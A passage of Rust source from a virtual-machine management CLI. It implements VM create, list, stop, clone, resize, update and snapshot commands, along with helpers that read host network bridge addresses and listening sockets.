                                    &[("want", want.as_str()), ("disk", &d), ("have", have)],
                                )));
                            }
                            Some(_) => {}
                            None => eprintln!(
                                "{}",
                                super::po::tf(
                                    "--distro {want}: image '{disk}' records no distro, cannot verify",
                                    &[("want", want.as_str()), ("disk", &d)],
                                )
                            ),
                        }
                    }
                    path
                }
                (None, None) => {
                    let store = super::vmimage::VmImageStore::open(super::util::state_root())?;
                    // With `--distro` the flag selects the official `base` image
                    // for that distro, after checking the VM image repository is
                    // reachable. Without it, the single golden VM image is used
                    // (the same helper `cluster kubeadm` uses) — this path used
                    // to fail with "run `vm image build` (or `pull`) first",
                    // which is a research task for an image the project
                    // publishes so it never has to be built by hand.
                    //
                    // Nothing is downloaded for a host with no backend to boot it.
                    let standing = delonix_vm::standing_backend_choice(&super::util::state_root())?;
                    delonix_vm::select_backend(backend.as_deref().or(standing.as_deref()))?;
                    let tag = match distro {
                        Some(d) => super::vmimage::resolve_or_pull_base_for_distro(&store, d)?,
                        None => super::cluster::resolve_or_pull_vm_image(&store, None, None)?,
                    };
                    image_meta = store.get(&tag).ok();
                    store.qcow2_path(&tag).to_string_lossy().into_owned()
                }
            };
            let (vcpus, memory, backend) =
                resolve_vm_defaults(vcpus, memory, backend, image_meta.as_ref());
            let backend = backend_for_image_firmware(
                backend,
                delonix_vm::standing_backend_choice(&super::util::state_root())?.as_deref(),
                image_meta.as_ref(),
            )?;
            let (kernel, initrd, cmdline) = image_boot_defaults(
                (kernel, initrd, cmdline),
                firmware.as_deref(),
                image_meta.as_ref(),
                &super::vmimage::VmImageStore::open(super::util::state_root())?,
            )?;
            // ADR-0068 D3: the ceiling is declared at create, cold, and never
            // below the boot size — a hotplug region narrower than the VM
            // already is would be nonsensical, not a fixed-up number.
            let memory_max_mib = match memory_max.as_deref() {
                Some(s) => Some(delonix_vm::parse_mem_mib(s).ok_or_else(|| {
                    Error::Invalid(super::po::tf(
                        "--memory-max: '{value}' is not a size this engine understands (e.g. \
                         2G, 1024M, 2Gi)",
                        &[("value", s)],
                    ))
                })?),
                None => None,
            };
            if let Some(max) = vcpus_max {
                if max < vcpus {
                    return Err(Error::Invalid(super::po::tf(
                        "--vcpus-max ({max}) cannot be smaller than --vcpus ({vcpus}): the \
                         ceiling is the most this VM can ever hotplug up to, not a target",
                        &[("max", &max.to_string()), ("vcpus", &vcpus.to_string())],
                    )));
                }
            }
            if let Some(max) = memory_max_mib {
                let boot_mib = delonix_vm::mem_mib(&memory);
                if max < boot_mib {
                    return Err(Error::Invalid(super::po::tf(
                        "--memory-max ({max} MiB) cannot be smaller than the boot memory \
                         ({boot} MiB)",
                        &[("max", &max.to_string()), ("boot", &boot_mib.to_string())],
                    )));
                }
            }
            // ALWAYS a cloud-init seed (unless an explicit `--seed`). Without a
            // datasource, the cloud image's cloud-init doesn't run the network
            // phase and the VM ends up with no IP nor route ("Network is
            // unreachable" in the guest, a real case). The minimal seed
            // (network-config DHCP + hostname = VM name) makes cloud-init bring
            // up the network and apply the ssh-keys/hostname when given.
            // Recorded before `ssh_keys` is moved into the seed, and only for
            // the generated-seed path: a caller who brought their OWN `--seed`
            // decided the accounts themselves, and we would be guessing.
            //
            // EXCEPT for an appliance (`cloud_init: false` in the image's
            // metadata — OPNsense, Proxmox, TrueNAS). Those install and
            // configure themselves; the seed would be an ISO nothing reads, on
            // a CD-ROM that changes the guest's device list for no reason.
            let appliance = image_meta.as_ref().is_some_and(|m| !m.uses_cloud_init());
            // Same shape, different reason: a REMOTE backend cannot read a file
            // from this filesystem at all. A NoCloud seed ISO is exactly that,
            // so generating one produces a path the node cannot open — and the
            // engine refuses `seed` for such a backend, which used to make even
            // a plain `vm create --backend proxmox` fail on a seed nobody
            // asked for. Proxmox has cloud-init of its own; wiring the keys
            // through to it is a separate piece of work, and until it exists
            // saying so beats generating something that cannot arrive.
            // `--hostname`/`--ssh-key` USED to be refused here for a remote
            // backend, and the message said the honest thing at the time: a
            // NoCloud seed is a file on this host and the guest runs elsewhere.
            // They are now INTENT (`VmConfig.hostname`/`ssh_keys`) and Proxmox
            // maps them to the node's own cloud-init, so the refusal is gone.
            //
            // `--user-data` stays refused, and the reason did not change: an
            // arbitrary user-data document has no equivalent in what the API can
            // set on a VM (it needs a snippet on the node's storage, which the
            // API's upload endpoint does not accept), so honouring it would mean
            // a second, privileged channel to the node.
            let remote = delonix_vm::backend_manages_own_storage(backend.as_deref());
            if remote && seed.is_none() && user_data.is_some() {
                return Err(Error::Invalid(
                    super::po::t(
                        "--user-data: a cloud-init user-data document is a file on THIS host and \
                         the VM runs on another machine, so it could never be read — use \
                         --hostname and --ssh-key, which the node's own cloud-init can deliver, \
                         or a local backend",
                    )
                    .into(),
                ));
            }
            if appliance && seed.is_none() {
                refuse_cloud_init_on_appliance(&[
                    (hostname.is_some(), "--hostname"),
                    (!ssh_keys.is_empty(), "--ssh-key"),
                    (user_data.is_some(), "--user-data"),
                ])?;
            }
            let injected_key = seed.is_none() && !ssh_keys.is_empty();
            // Did the seed directory exist BEFORE this invocation? `vm create` is
            // idempotent/auto-heal, so a re-create over a live VM must never have
            // its seed cleaned up underneath it — only a directory this call
            // brought into being is ours to remove. See `seed_to_clean` below.
            let vmdir = delonix_compute::vm::vms_root(
                &state_root(),
                namespace.as_deref().unwrap_or("default"),
            )
            .join(&name);
            let vmdir_existed = vmdir.exists();
            // Only a caller-supplied `--user-data` is packaged here now: it IS a
            // local file, so it is a seed by nature. `--hostname`/`--ssh-key`
            // travel as intent and the engine realizes them per backend — which
            // is what stopped this path from being local-only.
            let seed = match seed {
                Some(s) => Some(s),
                None if appliance => None,
                None if user_data.is_some() => {
                    let iso = generate_seed_iso(
                        namespace.as_deref().unwrap_or("default"),
                        &name,
                        hostname.as_deref(),
                        &ssh_keys,
                        user_data.as_deref(),
                        &[],
                        delonix_vm::cloudinit::SeedFs::for_boot(
                            kernel.as_deref(),
                            initrd.as_deref(),
                        ),
                        &network,
                    )?;
                    Some(iso.to_string_lossy().into_owned())
                }
                None => None,
            };
            let resolved_keys: Result<Vec<String>> =
                ssh_keys.iter().map(|s| resolve_ssh_key(s)).collect();
            let resolved_keys = resolved_keys?;
            // The seed is written BEFORE any backend is chosen, and everything
            // between here and `create_with` can fail: an unknown/unavailable
            // backend, `vm_admission_check` (no RAM on the host), the `--namespace`
            // refusal on libvirt, `prepare_local_overlay`. Every one of those used
            // to leave `<root>/vms/<name>/` behind — with `seed.iso` and a
            // `user-data` holding the injected SSH public key — invisible to
            // `vm ls` (no record) and unremovable by `vm rm` (which answers «no
            // such VM»). One directory per attempt, and the most likely trigger is
            // retrying the command that just failed. This repo has already had a
            // 45 GiB disk-pressure incident from the same class of unreaped orphan.
            let seed_to_clean = (!vmdir_existed).then(|| vmdir.clone());
            let cfg = VmConfig {
                policy_hold: false,
                disk_size_gib,
                name,
                disk,
                vcpus,
                memory,
                vcpus_max,
                memory_max_mib,
                // The same resolution the declarative path does above. Left to
                // `..Default::default()` it was `None`, so since #866 a
                // `vm create --network <declared> --backend libvirt` named a
                // libvirt network nobody defined and the domain did not start.
                network_subnet: super::network::subnet_of(&network),
                network,
                namespace,
                kernel,
                initrd,
                firmware,
                cmdline,
                seed,
                hostname: hostname.clone(),
                ci_user: None,
                ssh_keys: resolved_keys,
                cloud_init: appliance.then_some(false),
                restart_policy,
                hugepages,
                cpu_affinity,
                devices,
                backend,
                required_capabilities: require,
                net_mode,
                bridge,
                volumes: vec![],
                vnc,
                static_ip: ip,
                allow_mac_spoofing,
                allowed_source_prefixes: allow_source,
                published_ports: published_ports.clone(),
                // Off by default so `vm console` stays interactive; `--capture-serial`
                // redirects ttyS0 to a file instead, which `vm logs` and a log
                // shipper read. One guest serial port, so it is one or the other.
                serial_capture: capture_serial,
                // Advanced libvirt knobs are declarative-only (`kind: VirtualMachine`), not CLI flags.
                ..Default::default()
            };
            // Staged progress on STDERR (human), while STDOUT stays the bare VM
            // name (scriptable — unchanged contract). Replaces the raw
            // `qemu-img`/`virsh` chatter that leaked before (now captured in the
            // engine). Each `CreateStage` renders one step as it starts.
            eprintln!(
                "{}",
                super::po::tf("Creating VM '{name}'…", &[("name", &cfg.name)])
            );
            // Same live display as `vm image build`: a spinner while a stage runs, a
            // green tick and how long it took when it ends. The engine reports
            // only that a stage STARTED, so each report closes the previous one
            // — correct here because a stage that failed never reaches the next
            // (and the one left open closes with ✗ on the way out, from `Drop`).
            // Parsed BEFORE anything is created: a typo in `--rm-after` must not
            // leave behind a VM that was meant to be throwaway.
            let ephemeral = ephemeral_policy(rm, rm_after.as_deref())?;
            let prog = std::cell::RefCell::new(super::output::Progress::new());
            let render = |s: delonix_vm::CreateStage| {
                use delonix_vm::CreateStage::*;
                let (step, icon) = match s {
                    Disk => (super::po::t("preparing the overlay disk"), "💽"),
                    Network => (super::po::t("configuring the network"), "🌐"),
                    Define => (super::po::t("defining the domain"), "📋"),
                    Start => (super::po::t("starting the VM"), "▶"),
                };
                let mut p = prog.borrow_mut();
                p.ok();
                p.step(step, icon);
            };
            // Through the same failure path as the create itself, so a refusal
            // cleans the seed directory the way a failed create does.
            let created =
                refuse_inert_vm_isolation(cfg.namespace.as_deref(), cfg.backend.as_deref())
                    .and_then(|()| {
                        delonix_vm::create_with(&base, &cfg, &render).map_err(Into::into)
                    });
            // The last stage has no successor to close it, so it is closed here
            // — before anything else prints, or the tick lands after the line
            // that says the VM is up.
            if created.is_ok() {
                prog.borrow_mut().ok();
            }
            drop(prog);
            let vm = match created {
                Ok(vm) => vm,
                Err(e) => {
                    // Best-effort, and it must never mask the real error: the
                    // operator needs to read why the create failed, not why the
                    // cleanup did.
                    if let Some(dir) = &seed_to_clean {
                        let _ = std::fs::remove_dir_all(dir);
                    }
                    return Err(e);
                }
            };
            announce_source_grants(&base, &vm);
            // "started" and not "is up": everything that has happened by this
            // point is that the VMM process exists. Whether the guest booted is
            // what `--wait` goes and finds out, and it is the only thing
            // entitled to say "is up".
            // Every later question is about THIS VM: by its full reference, or
            // a VM made with `--namespace` is looked for in `default`.
            let at = vm_ref(&vm);
            if let Some(grace) = ephemeral {
                mark_ephemeral(&at, grace)?;
                eprintln!(
                    "{}",
                    if grace == 0 {
                        super::po::tf(
                            "throwaway VM: it is destroyed as soon as it is stopped",
                            &[],
                        )
                    } else {
                        super::po::tf(
                            "throwaway VM: it is destroyed {after} after it is stopped",
                            &[("after", &fmt_grace(grace))],
                        )
                    }
                );
            }
            eprintln!(
                "{}",
                super::po::tf("✓ VM '{name}' started.", &[("name", &vm.name)])
            );
            println!("{}", vm.name);
            // Honest signal instead of a silent `IP <none>`: a libvirt VM that
            // fell back to user-mode (session SLIRP) never gets a reachable IP.
            if vm.backend.contains("libvirt") && vm.tap == "user" {
                output::warn(super::po::t(
                    "user-mode network: this VM will have no reachable IP — join the `libvirt` group (nat mode then becomes the default), or pass `--net-mode nat|bridge`",
                ));
            }
            super::vm_publish::warn_not_forwarded(&vm);
            // Dynamic boot: --console attaches to the serial console (watch the
            // boot live); --wait shows a spinner until the VM gets an IP.
            if console {
                return cmd_console(&base, &at, None);
            }
            if wait {
                wait_for_boot(&base, &at, std::time::Duration::from_secs(boot_timeout))?;
            }
            let fresh = delonix_vm::status(&base, &at).ok();
            let ip = fresh.as_ref().and_then(|v| v.ip.clone());
            let ssh_user = fresh.as_ref().map(|v| default_ssh_user(v));
            print_vm_next_steps(&at, ip.as_deref(), injected_key, ssh_user, ephemeral);
            Ok(())
        }
        VmCmd::Image { action } => super::vmimage::run(action),
        VmCmd::DefaultBackend { set, clear } => {
            if clear {
                let target = super::providers_config::write_target()?;
                super::providers_config::set_default_in(&target, None)?;
                // The legacy default would otherwise answer in its place.
                delonix_vm::clear_default_backend(&base)?;
                println!(
                    "{}",
                    super::po::tf(
                        "default provider cleared in {path} (falls back to auto-detection)",
                        &[("path", &target.display().to_string())]
                    )
                );
            } else if let Some(backend) = set {
                let canon = delonix_vm::valid_backend_name(&backend)?;
                let target = super::providers_config::write_target()?;
                super::providers_config::set_default_in(&target, Some(canon))?;
                // Moved, not copied: the legacy file would be one more place
                // for the answer to live, and it loses to this one anyway.
                delonix_vm::clear_default_backend(&base)?;
                println!(
                    "{}",
                    super::po::tf(
                        "default provider set to {backend} in {path}",
                        &[("backend", canon), ("path", &target.display().to_string())]
                    )
                );
            } else {
                // The node's providers file wins over the legacy default
                // (ADR-0054 D3), so it is what this command reports first.
                let from_file = match delonix_vm::configured_default_backend() {
                    Some(Ok(Some(name))) => Some(name.clone()),
                    Some(Err(why)) => return Err(Error::Invalid(why.clone())),
                    _ => None,
                };
                let legacy = delonix_vm::get_default_backend(&base);
                if from_file.is_none() && legacy.is_some() {
                    eprintln!(
                        "{}",
                        super::po::t(
                            "note: this default comes from the legacy per-root setting — \
                             `vm default-backend --set` moves it into the providers file"
                        )
                    );
                }
                let current = from_file.clone().or(legacy);
                if let Some(name) = &current {
                    // Named but not usable here: say so, instead of printing a
                    // name `vm create` would then refuse without warning.
                    if delonix_vm::valid_backend_name(name).is_err() {
                        eprintln!(
                            "{}",
                            super::po::tf(
                                "warning: '{name}' is the default VM provider, but this process \
                                 has no configuration for it — `vm create` without --backend will \
                                 refuse",
                                &[("name", name)]
                            )
                        );
                    }
                }
                match current {
                    Some(b) => println!("{b}"),
                    None => println!(
                        "{}",
                        super::po::t(
                            "none (auto-detection: cloud-hypervisor if installed, else libvirt)"
                        )
                    ),
                }
            }
            Ok(())
        }
        VmCmd::Ls {
            ports,
            output,
            all,
            quiet,
            namespace,
            credentials,
            reveal,
        } => {
            // Opened once, and only when asked: the catalogue lookup maps a
            // VM's disk back to the image it was made from.
            let images = if credentials {
                super::vmimage::VmImageStore::open(base.to_path_buf()).ok()
            } else {
                None
            };
            let cred = |vm: &delonix_compute::Vm| credentials_of(vm, images.as_ref(), reveal);
            // A throwaway VM whose guest powered itself off never went through
            // `vm stop`; this is where such a VM is noticed.
            reap_ephemeral(&base);
            let output = super::config::resolve_output(&base, output);
            // One filter, applied once, before either renderer sees a row —
            // table and JSON cannot disagree about what `--namespace` means.
            let filter = |vms: Vec<delonix_compute::Vm>| -> Vec<delonix_compute::Vm> {
                vms.into_iter()
                    .filter(|vm| match namespace.as_deref() {
                        None => true,
                        Some(ns) => vm.namespace == ns,
                    })
                    // `-A` here and not in the renderers, for the reason the
                    // comment above already gives: one filter, applied once, so
                    // the table and the JSON cannot disagree about what this
                    // listing contains.
                    // Paused is UP too: its vCPUs are frozen, not gone, and it holds
                    // its memory and its domain. `docker ps` lists a paused
                    // container, and so does `container ls` here; hiding one made a
                    // `vm pause` look like the VM had vanished.
                    // A suspended VM is expected back, so it is listed for the same
                    // reason, though it holds no memory.
                    .filter(|vm| {
                        all || vm.is_suspended()
                            || matches!(
                                vm.status,
                                delonix_model::records::Status::Running
                                    | delonix_model::records::Status::Paused
                            )
                    })
                    .collect()
            };
            // `-q` prints one name per line (VMs are addressed by name), after
            // the same `--all`/`--namespace` filter the table sees. JSON wins
            // over `--quiet`, the precedence `container ps` also applies.
            if quiet && output != super::output::OutputFormat::Json {
                for vm in filter(delonix_vm::list(&base)?) {
                    println!("{}", vm.name);
                }
                return Ok(());
            }
            let svc_index = super::svc::SvcIndex::load();
            if output == super::output::OutputFormat::Json {
                let rows: Vec<VmLsRow> = filter(delonix_vm::list(&base)?)
                    .into_iter()
                    .map(|vm| {
                        let mut row = ls_row(&vm);
                        row.services = svc_index.rows(&vm.name, &vm.namespace, vm.ip.as_deref());
                        row.credentials = credentials.then(|| cred(&vm));
                        // The probe does live network I/O — only when --ports (like the column).
                        row.ports_open = ports.then(|| fmt_open_ports(&vm));
                        row
                    })
                    .collect();
                return output::print_json(&rows);
            }
            // IMAGE/BACKEND/AGE are the columns a STOPPED VM can still answer,
            // and a stopped VM is most of what `vm ls` shows: `UPTIME` has
            // nothing to report, and without these the row said only that
            // something with 4 vCPUs exists. NAMESPACE joins them because the
            // isolation it names is invisible everywhere else in this listing.
            let mut cols = vec![
                "NAME",
                "IMAGE",
                "BACKEND",
                "VCPUS",
                "MEMORY",
                "STATUS",
                "IP",
                "SVC",
                "AGE",
                "UPTIME",
                "NAMESPACE",
                "ROLE",
                "GPU",
                "PUBLISHED",
            ];
            if ports {
                cols.push("PORTS OPEN");
            }
            if credentials {
                cols.push("USER");
                cols.push("PASSWORD");
            }
            let mut t = output::Table::new(&cols)
                // VCPUS is a count — right-aligned like the sizes.
                .right_align(3);
            for vm in filter(delonix_vm::list(&base)?) {
                let login = credentials.then(|| cred(&vm).cells());
                // Probed BEFORE the row is built: the row moves fields out of
                // `vm`, and the probe needs the whole record to decide which
                // netns to run in (see `fmt_open_ports`).
                let ports_cell = ports.then(|| fmt_open_ports(&vm));
                let mut row = vec![
                    vm.name.clone(),
                    fmt_vm_image(&vm.disk),
                    vm.backend.clone(),
                    vm.vcpus.to_string(),
                    vm.memory.clone(),
                    vm_status_word(&vm),
                    vm.ip.clone().unwrap_or_else(|| "<none>".into()),
                    super::svc::cell(&svc_index.rows(&vm.name, &vm.namespace, vm.ip.as_deref())),
                    output::fmt_age(vm.created_unix),
                    fmt_vm_uptime(vm.started_unix),
                    // `default` is what every record that never asked for a
                    // namespace carries, so printing it on every row is a column
                    // of noise — it becomes a dash, and `drop_uninformative`
                    // removes it entirely on a host that uses no namespaces.
                    //
                    // Unless the operator asked for a namespace by name: then
                    // the column IS the answer, and blanking it to `-` would
                    // drop the one thing `--namespace default` was run to see.
                    if namespace.is_none() && vm.namespace == "default" {
                        "-".to_string()
                    } else {
                        vm.namespace.clone()
                    },
                    vm_role(&vm.name).to_string(),
                    fmt_vm_gpu(&vm.devices),
                    // The host ports the record holds (ADR-0130 D3); a dash
                    // when none, so `drop_uninformative` hides the column on a
                    // host where no VM publishes anything.
                    super::vm_publish::shown(&vm.boot.published_ports)
                        .unwrap_or_else(|| "-".to_string()),
                ];
                if let Some(cell) = ports_cell {
                    row.push(cell);
                }
                if let Some((user, password)) = login {
                    row.push(user);
                    row.push(password);
                }
                t.row(row);
            }
            // Twelve columns would wrap on any ordinary terminal. They do not,
            // because the ones with nothing to say are not printed — see
            // `drop_uninformative`.
            t.drop_uninformative().print();
            Ok(())
        }
        VmCmd::Console { name, escape } => cmd_console(&base, &name, escape.as_deref()),
        VmCmd::Logs { name, follow, tail } => cmd_vm_logs(&base, &name, follow, tail),
        VmCmd::Ssh {
            target,
            user,
            identity,
            command,
        } => cmd_ssh(
            &base,
            &target,
            user.as_deref(),
            identity.as_deref(),
            &command,
        ),
        VmCmd::Vnc { name } => cmd_vnc(&base, &name),
        VmCmd::Reach => cmd_reach(&base),
        VmCmd::Bridge {
            network,
            vm_subnet,
            apply,
        } => super::vmbridge::bridge(&network, vm_subnet, apply),
        VmCmd::Unbridge {
            network,
            vm_subnet,
            apply,
        } => super::vmbridge::unbridge(&network, vm_subnet, apply),
        VmCmd::Destroy {
            names,
            force,
            purge_disks,
            if_stopped,
        } => {
            let names: Vec<String> = if if_stopped {
                names
                    .into_iter()
                    .filter(|n| {
                        !delonix_vm::status(&base, n).is_ok_and(|v| {
                            v.is_suspended() || v.status == delonix_model::records::Status::Running
                        })
                    })
                    .collect()
            } else {
                names
            };
            if names.is_empty() {
                return Ok(());
            }
            cmd_destroy(&base, &names, force, purge_disks)
        }
        VmCmd::Stop { name, time } => {
            let grace = std::time::Duration::from_secs(time);
            let outcome = delonix_vm::stop_within(&base, &name, grace)?;
            println!("{name}");
            say_power_cut(&name, outcome, grace);
            if delonix_vm::status(&base, &name).is_ok_and(|v| v.is_suspended()) {
                eprintln!(
                    "{}",
                    super::po::tf(
                        "VM '{name}' is suspended and holds no memory: nothing to stop. `delonix vm start {name}` continues it, `delonix vm restart {name}` discards its saved memory and boots.",
                        &[("name", &name)],
                    )
                );
            }
            after_stopped(&base, &name);
            Ok(())
        }
        VmCmd::Start {
            name,
            wait,
            boot_timeout,
        } => {
            let vm = delonix_vm::start(&base, &name)?;
            announce_source_grants(&base, &vm);
            println!("{name}");
            if wait {
                wait_for_boot(&base, &name, std::time::Duration::from_secs(boot_timeout))?;
            }
            Ok(())
        }
        VmCmd::Restart {
            name,
            wait,
            boot_timeout,
            time,
        } => {
            let grace = std::time::Duration::from_secs(time);
            let (vm, outcome) = delonix_vm::restart_within(&base, &name, grace)?;
            say_power_cut(&name, outcome, grace);
            announce_source_grants(&base, &vm);
            println!("{name}");
            if wait {
                wait_for_boot(&base, &name, std::time::Duration::from_secs(boot_timeout))?;
            }
            Ok(())
        }
        VmCmd::Clone {
            source,
            name,
            wait,
            boot_timeout,
        } => {
            let vm = delonix_vm::clone_vm(&base, &source, &name)?;
            eprintln!(
                "{}",
                super::po::tf(
                    "✓ VM '{name}' cloned from '{source}'.",
                    &[("name", &vm.name), ("source", &source)]
                )
            );
            println!("{}", vm.name);
            if wait {
                wait_for_boot(
                    &base,
                    &vm_ref(&vm),
                    std::time::Duration::from_secs(boot_timeout),
                )?;
            }
            Ok(())
        }
        VmCmd::Template { name } => {
            if delonix_vm::status(&base, &name)
                .is_ok_and(|v| v.status == delonix_model::records::Status::Running)
            {
                eprintln!(
                    "{}",
                    super::po::tf(
                        "VM '{name}' is running: it is shut down first, a template does not run",
                        &[("name", &name)]
                    )
                );
            }
            delonix_vm::mark_template(&base, &name)?;
            eprintln!(
                "{}",
                super::po::tf(
                    "✓ VM '{name}' is now a template (clone it with `delonix vm clone`).",
                    &[("name", &name)]
                )
            );
            println!("{name}");
            Ok(())
        }
        VmCmd::Migrate {
            name,
            host,
            user,
            ssh_key,
            ssh_port,
            network,
            backend,
            vcpus,
            memory,
            remove_source,
        } => cmd_migrate(
            &base,
            &name,
            &host,
            &user,
            ssh_key.as_deref(),
            ssh_port,
            &network,
            backend.as_deref(),
            vcpus,
            memory.as_deref(),
            remove_source,
        ),
        VmCmd::Pause { name } => {
            delonix_vm::pause(&base, &name)?;
            println!("{name}");
            Ok(())
        }
        VmCmd::Unpause { name } => {
            delonix_vm::unpause(&base, &name)?;
            println!("{name}");
            Ok(())
        }
        VmCmd::Suspend { name } => {
            delonix_vm::suspend(&base, &name)?;
            println!("{name}");
            Ok(())
        }
        VmCmd::CloudInit {
            name,
            hostname,
            user,
            ssh_keys,
        } => {
            let keys = if ssh_keys.is_empty() {
                None
            } else {
                Some(
                    ssh_keys
                        .iter()
                        .map(|k| resolve_ssh_key(k))
                        .collect::<Result<Vec<String>>>()?,
                )
            };
            let vm = delonix_vm::set_cloud_init(
                &base,
                &name,
                hostname.as_deref(),
                user.as_deref(),
                keys,
            )?;
            println!(
                "{name}: hostname {}, {} key(s)",
                vm.boot.hostname.as_deref().unwrap_or(&name),
                vm.boot.ssh_keys.len()
            );
            Ok(())
        }
        VmCmd::Resize {
            name,
            vcpus,
            memory,
            disk_size_gib,
            vcpus_max,
            memory_max,
            no_hotplug,
        } => {
            let req = resize_request_from_flags(
                vcpus,
                memory,
                disk_size_gib,
                vcpus_max,
                memory_max.as_deref(),
                no_hotplug,
            )?;
            let vm = delonix_vm::resize_shape(&base, &name, &req)?;
            print!("{name}: {} vCPU, {}", vm.vcpus, vm.memory);
            if let Some(gib) = disk_size_gib {
                print!(", disk >= {gib}G");
            }
            println!();
            Ok(())
        }
        VmCmd::Update {
            name,
            vcpus,
            memory,
            wait_secs,
            disk_add,
            nic_add,
            disk_rm,
            nic_rm,
            publish_add,
            publish_rm,
        } => {
            let wait = std::time::Duration::from_secs(wait_secs);
            let ports_asked = !publish_add.is_empty() || !publish_rm.is_empty();
            if ports_asked {
                let (vm, pending) =
                    super::vm_publish::update(&base, &name, &publish_add, &publish_rm)?;
                print_published_ports(&name, &vm, pending);
            }
            let changes = device_changes(&disk_add, &nic_add, &disk_rm, &nic_rm)?;
            // A hot-added host block device is passthrough into a RUNNING
            // guest — the same hole `vm create --device` and a manifest's
            // `extraDisks: /dev/…` are judged for. Asked only when one is
            // named, so an ordinary image disk logs no admission event.
            let host_devices: Vec<String> = changes
                .iter()
                .filter_map(|c| match c {
                    delonix_vm::DeviceChange::AddDisk(d) => {
                        names_a_host_device(&d.source).then(|| format!("--disk-add {}", d.source))
                    }
                    _ => None,
                })
                .collect();
            if !host_devices.is_empty() {
                super::policy::enforce(
                    &base,
                    &name,
                    &super::policy::Request::virtual_machine(None, &host_devices, None),
                )?;
            }
            let mut partial_reason: Option<String> = None;
            for change in changes {
                let (_, outcome) = delonix_vm::change_device(&base, &name, change.clone(), wait)?;
                match outcome {
                    None => println!("{name}: {}", device_change_label(&change, false)),
                    Some(delonix_vm::HotplugOutcome::Complete) => {
                        println!("{name}: {} (complete)", device_change_label(&change, true))
                    }
                    Some(delonix_vm::HotplugOutcome::Partial { reason }) => {
                        println!("{name}: {} (partial)", device_change_label(&change, true));
                        partial_reason.get_or_insert(reason);
                    }
                }
            }
            if vcpus.is_none() && memory.is_none() {
                if let Some(reason) = partial_reason {
                    return Err(Error::coded(8504, Error::Timeout(reason)));
                }
                if disk_add.is_empty()
                    && nic_add.is_empty()
                    && disk_rm.is_empty()
                    && nic_rm.is_empty()
                    && !ports_asked
                {
                    // The engine's own refusal names what to give.
                    delonix_vm::update(&base, &name, None, None, wait)?;
                }
                return Ok(());
            }
            let (vm, outcomes) = delonix_vm::update(&base, &name, vcpus, memory.as_deref(), wait)?;
            if outcomes.is_empty() {
                // Cold path: the VM was stopped, so `vm update` IS `vm resize` there.
                println!("{name}: {} vCPU, {}", vm.vcpus, vm.memory);
                return Ok(());
            }
            for (field, outcome) in outcomes {
                let value = match field {
                    "vcpus" => vm.vcpus.to_string(),
                    "memory" => vm.memory.clone(),
                    _ => String::new(),
                };
                match outcome {
                    delonix_vm::HotplugOutcome::Complete => {
                        println!("{name}: {field} -> {value} (complete)");
                    }
                    delonix_vm::HotplugOutcome::Partial { reason } => {
                        println!("{name}: {field} -> {value} (partial)");
                        partial_reason.get_or_insert(reason);
                    }
                }
            }
            if let Some(reason) = partial_reason {
                return Err(Error::coded(8504, Error::Timeout(reason)));
            }
            Ok(())
        }
        VmCmd::Move {
            name,
            node,
            namespace,
            live,
            with_local_disks,
            target_storage,
        } => {
            // `--namespace` re-homes a stopped VM to another isolation namespace
            // (ADR-0086 D7); `--node` migrates it to another cluster node. clap
            // guarantees exactly one is present.
            if let Some(new_ns) = namespace {
                let vm = delonix_vm::move_namespace(&base, &name, &new_ns)?;
                println!(
                    "{}",
                    super::po::tf(
                        "vm/{name} moved to namespace '{ns}' — start it to boot under the new identity",
                        &[("name", &vm.name), ("ns", &vm.namespace)],
                    )
                );
                Ok(())
            } else {
                let node = node.expect("clap requires --node unless --namespace");
                let opts = delonix_vm::MoveOptions {
                    live,
                    with_local_disks,
                    target_storage,
                };
                let vm = delonix_vm::move_to_node(&base, &name, &node, &opts)?;
                println!("{name}: {}", vm.api_socket);
                Ok(())
            }
        }
        VmCmd::Snapshot { action } => match action {
            VmSnapshotCmd::Create { vm, snapshot } => {
                delonix_vm::snapshot(&base, &vm, &snapshot)?;
                println!("{snapshot}");
                Ok(())
            }
            VmSnapshotCmd::Ls { vm } => {
                for s in delonix_vm::snapshots(&base, &vm)? {
                    println!("{s}");
                }
                Ok(())
            }
            VmSnapshotCmd::Rm { vm, snapshot } => {
                delonix_vm::delete_snapshot(&base, &vm, &snapshot)?;
                println!("{snapshot}");
                Ok(())
            }
            VmSnapshotCmd::Restore { vm, snapshot } => {
                delonix_vm::restore(&base, &vm, &snapshot)?;
                println!("{vm}");
                Ok(())
            }
        },
        VmCmd::Prune { stopped, force } => cmd_prune(&base, stopped, force),
        VmCmd::Apply { file } => {
            let path = manifest::resolve_path(file)?;
            let docs = manifest::load(&path)?;
            let dir = path.parent().unwrap_or_else(|| std::path::Path::new("."));
            apply(&docs, dir)
        }
    }
}

/// IPv4 gateways of the host's libvirt VM networks (the `virbr*` bridge
/// addresses) — what a `nat` VM uses to reach a host-published service.
/// Best-effort: no `ip` tool → empty, and `vm reach` still shows the port binds.
fn libvirt_gateways() -> Vec<String> {
    match Command::new("ip")
        .args(["-br", "-4", "addr", "show"])
        .output()
    {
        Ok(o) if o.status.success() => parse_ip_gateways(&String::from_utf8_lossy(&o.stdout)),
        _ => Vec::new(),
    }
}

/// Parses `ip -br -4 addr show` output → the IPv4 addresses of `virbr*`
/// bridges. Pure — tested without the `ip` tool.
fn parse_ip_gateways(out: &str) -> Vec<String> {
    let mut gws = Vec::new();
    for line in out.lines() {
        let mut it = line.split_whitespace();
        let iface = it.next().unwrap_or("");
        if !iface.starts_with("virbr") {
            continue;
        }
        if let Some(cidr) = it.find(|s| s.contains('.')) {
            if let Some((ip, _)) = cidr.split_once('/') {
                gws.push(ip.to_string());
            }
        }
    }
    gws
}

/// Map `<proto>/<host_port> -> bind address` for every listening socket, read
/// natively from `/proc/net/{tcp,tcp6,udp,udp6}` (KRN-0014: no fork of `ss`,
/// no text parse of an external tool — the same data `ss` itself reads).
///
/// The LIVE truth of where a published port is bound. A publish now records its
/// resolved address, but reading the wire stays the right answer here: it is the
/// only one that also covers a record written before that (no address in the
/// spec), a port a VM could reach that this engine never published, and a
/// container whose publish was torn down underneath it.
///
/// UDP is listed too (the `udp`/`udp6` tables, which `vm reach` used to miss
/// entirely): a UDP publish was invisible here, which is exactly the case someone
/// checks when a SIP or DNS service does not answer from inside a VM. Keyed per
/// transport because `tcp/5070` and `udp/5070` are independent bindings. Prefers a
/// non-loopback bind when one key has more than one listener. Best-effort: a
/// missing `/proc` table (e.g. IPv6 disabled → no `tcp6`) simply contributes
/// nothing for that transport, exactly as `ss` would have shown it.
fn listening_binds() -> std::collections::HashMap<String, String> {
    let mut m = std::collections::HashMap::new();
    for (path, proto, is_tcp) in [
        ("/proc/net/tcp", "tcp", true),
